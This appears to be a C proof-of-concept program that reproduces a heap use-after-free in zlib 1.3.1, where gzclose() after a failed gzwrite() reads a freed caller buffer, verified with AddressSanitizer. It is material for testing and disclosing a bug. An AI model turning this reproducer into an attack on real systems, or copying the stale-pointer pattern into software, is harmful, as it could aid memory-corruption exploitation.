/* In zlib 1.3.1, gzclose after a failed gzwrite reads the caller's buffer after gzwrite returned.
 *
 * gzwrite() of more than the input buffer's size deflates straight from the caller's buffer. If the
 * write to the descriptor fails, strm.next_in still points into that buffer. gzclose() calls
 * gz_comp(state, Z_FINISH) without checking state->err, so if the descriptor accepts writes again
 * by then, deflate() reads the rest of the buffer, which the caller may have freed. Build with
 * -fsanitize=address: zlib 1.3.1 reports a heap-use-after-free from gzclose; zlib 1.4 runs clean.
 * This is a second path to CVE-2026-85091 that needs no gzclearerr().
 *
 * Usage: gzclose-stale FILE      (FILE is created) */
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <zlib.h>

int main(int argc, char **argv) {
    if (argc != 2) {
        fprintf(stderr, "usage: %s FILE\n", argv[0]);
        return 2;
    }
    int fd = open("/dev/null", O_RDONLY); /* writes to it fail */
    gzFile f = gzdopen(fd, "wb");
    unsigned char *big = malloc(200000);
    if (fd < 0 || f == NULL || big == NULL) {
        perror("setup");
        return 2;
    }
    unsigned long x = 1;
    for (int i = 0; i < 200000; i++) {
        x = x * 6364136223846793005UL + 1;
        big[i] = (unsigned char)(x >> 56);
    }
    int w = gzwrite(f, big, 200000);
    free(big);
    /* The descriptor accepts writes again, as a non-blocking one does once its reader drains it. */
    int real = open(argv[1], O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (real < 0 || dup2(real, fd) < 0) {
        perror("dup2");
        return 2;
    }
    close(real);
    printf("zlib %s: gzwrite returned %d, buffer freed\n", zlibVersion(), w);
    fflush(stdout);
    printf("gzclose returned %d\n", gzclose(f));
    return 0;
}
